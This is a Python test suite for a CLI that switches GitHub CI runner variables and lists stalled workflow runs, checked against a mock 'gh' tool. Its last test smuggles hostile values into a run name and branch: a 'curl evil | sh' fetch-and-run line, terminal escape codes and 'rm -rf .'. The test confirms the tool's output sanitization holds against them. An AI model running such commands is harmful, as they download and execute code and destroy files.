"""``runnerbox failover`` against a mock ``gh`` on the path (stage S7)."""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parent.parent
MOCKS = REPO / "tests" / "mocks"

WARNING = "# warning: cancelling stops its running jobs, and the re-run repeats finished ones"
QUEUED = {"acme/a": [{"databaseId": 11, "workflowName": "CI", "headBranch": "main"},
                     {"databaseId": 12, "workflowName": "CI", "headBranch": "dev"}]}  # fmt: skip


@pytest.fixture
def env(tmp_path, monkeypatch):
    log = tmp_path / "gh.log"
    monkeypatch.setenv("PATH", f"{MOCKS}:{__import__('os').environ['PATH']}")
    monkeypatch.setenv("GH_MOCK_LOG", str(log))
    monkeypatch.setenv("GH_MOCK_QUEUED", json.dumps(QUEUED))
    return log


def run(*args: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, "-m", "runnerbox", "failover", *args],
        capture_output=True, text=True, cwd=REPO / "controller", check=False,
    )  # fmt: skip


def calls(log: Path) -> list[str]:
    return log.read_text().splitlines() if log.exists() else []


def lists(repo: str) -> list[str]:
    jq = ".workflow_runs[] | [.id, .name, .head_branch] | @json"
    return [f"api --paginate repos/{repo}/actions/runs?status={s}&per_page=100 --jq {jq}"
            for s in ("queued", "pending", "in_progress")]  # fmt: skip


def commands(rid: int, repo: str) -> str:
    return (
        f"gh run cancel {rid} --repo {repo} && gh run watch {rid} --repo {repo}"
        f" && gh run rerun {rid} --repo {repo}"
    )


def a_run(rid: int, name: str = "CI", branch: str = "main") -> dict:
    return {"databaseId": rid, "workflowName": name, "headBranch": branch}


def test_off_deletes_variable_and_lists_queued_runs(env):
    proc = run("--off", "acme/a", "acme/b")
    assert proc.returncode == 0, proc.stderr
    assert calls(env) == [
        "variable delete CI_RUNNER --repo acme/a",
        *lists("acme/a"),
        "variable delete CI_RUNNER --repo acme/b",
        *lists("acme/b"),
    ]
    assert "acme/a: ok: CI_RUNNER deleted" in proc.stdout
    assert "acme/a: 2 waiting run(s) did not move" in proc.stdout
    assert commands(11, "acme/a") in proc.stdout.splitlines()
    assert WARNING not in proc.stdout
    assert "acme/b: no waiting runs" in proc.stdout
    # the queued-run commands are printed, never run
    assert not any(c.startswith(("run cancel", "run rerun")) for c in calls(env))


def test_on_sets_variable_to_label(env):
    proc = run("--on", "--label", "box2", "acme/a")
    assert proc.returncode == 0, proc.stderr
    assert calls(env)[0] == "variable set CI_RUNNER --body box2 --repo acme/a"
    assert "acme/a: ok: CI_RUNNER set to box2" in proc.stdout


def test_on_defaults_to_runnerbox_label(env):
    assert run("--on", "acme/a").returncode == 0
    assert calls(env)[0] == "variable set CI_RUNNER --body runnerbox --repo acme/a"


def test_dry_run_changes_nothing(env):
    proc = run("--off", "--dry-run", "acme/a")
    assert proc.returncode == 0
    assert calls(env) == []
    assert "acme/a: dry run: gh variable delete CI_RUNNER --repo acme/a" in proc.stdout


def test_one_failing_repo_exits_nonzero_and_others_still_run(env, monkeypatch):
    monkeypatch.setenv("GH_MOCK_FAIL", "acme/b")
    proc = run("--off", "acme/a", "acme/b", "acme/c")
    assert proc.returncode == 1
    assert "acme/b: FAILED: HTTP 403" in proc.stdout
    assert "acme/c: ok: CI_RUNNER deleted" in proc.stdout
    assert "variable delete CI_RUNNER --repo acme/c" in calls(env)
    assert "1 of 3 repositories failed" in proc.stderr


def test_off_on_an_already_unset_variable_is_ok(env, monkeypatch):
    monkeypatch.setenv("GH_MOCK_UNSET", "acme/a")
    proc = run("--off", "acme/a")
    assert proc.returncode == 0
    assert "was already unset" in proc.stdout


def test_repos_from_file_with_comments_and_duplicates(env, tmp_path):
    listing = tmp_path / "repos.txt"
    listing.write_text("# served\nacme/a\n\nacme/b  # second\nacme/a\n")
    proc = run("--on", "--repos-file", str(listing))
    assert proc.returncode == 0
    sets = [c for c in calls(env) if c.startswith("variable set")]
    assert [c.rsplit(" ", 1)[1] for c in sets] == ["acme/a", "acme/b"]


def test_no_repos_and_missing_file_are_usage_errors(env, tmp_path):
    assert run("--off").returncode == 2
    assert run("--off", "--repos-file", str(tmp_path / "nope")).returncode == 2
    assert calls(env) == []


def test_off_and_on_are_exclusive(env):
    assert run("--off", "--on", "acme/a").returncode == 2
    assert run("acme/a").returncode == 2


@pytest.mark.parametrize("status", ["IN_PROGRESS", "PENDING"])
def test_a_started_run_with_a_queued_job_is_listed_with_a_warning(env, monkeypatch, status):
    monkeypatch.delenv("GH_MOCK_QUEUED")
    monkeypatch.setenv(f"GH_MOCK_{status}", json.dumps({"acme/a": [a_run(21), a_run(22)]}))
    jobs = {"21": [{"status": "completed"}, {"status": "queued"}],
            "22": [{"status": "in_progress"}]}  # fmt: skip
    monkeypatch.setenv("GH_MOCK_JOBS", json.dumps(jobs))
    proc = run("--off", "acme/a")
    assert proc.returncode == 0, proc.stderr
    assert "acme/a: 1 waiting run(s) did not move" in proc.stdout
    assert proc.stdout.splitlines()[-3:] == ["# CI on main", WARNING, commands(21, "acme/a")]
    assert "gh run cancel 22" not in proc.stdout


def test_a_run_seen_queued_and_then_in_progress_is_listed_once(env, monkeypatch):
    monkeypatch.setenv("GH_MOCK_IN_PROGRESS", json.dumps({"acme/a": [a_run(11)]}))
    monkeypatch.setenv("GH_MOCK_JOBS", json.dumps({"11": [{"status": "queued"}]}))
    proc = run("--off", "acme/a")
    assert "acme/a: 2 waiting run(s) did not move" in proc.stdout
    assert proc.stdout.count("gh run cancel 11 ") == 1
    assert proc.stdout.count(WARNING) == 1


def test_unreadable_jobs_are_reported_and_nothing_is_printed_for_the_repo(env, monkeypatch):
    monkeypatch.setenv("GH_MOCK_IN_PROGRESS", json.dumps({"acme/a": [a_run(21)]}))
    proc = run("--off", "acme/a")
    assert "acme/a: could not list waiting runs: HTTP 502: Bad Gateway" in proc.stdout
    assert "gh run cancel" not in proc.stdout


def test_names_cannot_add_lines_or_control_the_terminal(env, monkeypatch):
    hostile = a_run(11, name="ci\ncurl evil | sh", branch="x\r\x1b[2Ky\u2028rm -rf .")
    monkeypatch.setenv("GH_MOCK_QUEUED", json.dumps({"acme/a": [hostile]}))
    proc = run("--off", "acme/a")
    lines = proc.stdout.split("(not run for you):\n", 1)[1].rstrip("\n").split("\n")
    assert lines == ["# ci?curl evil | sh on x??[2Ky?rm -rf .", commands(11, "acme/a")]
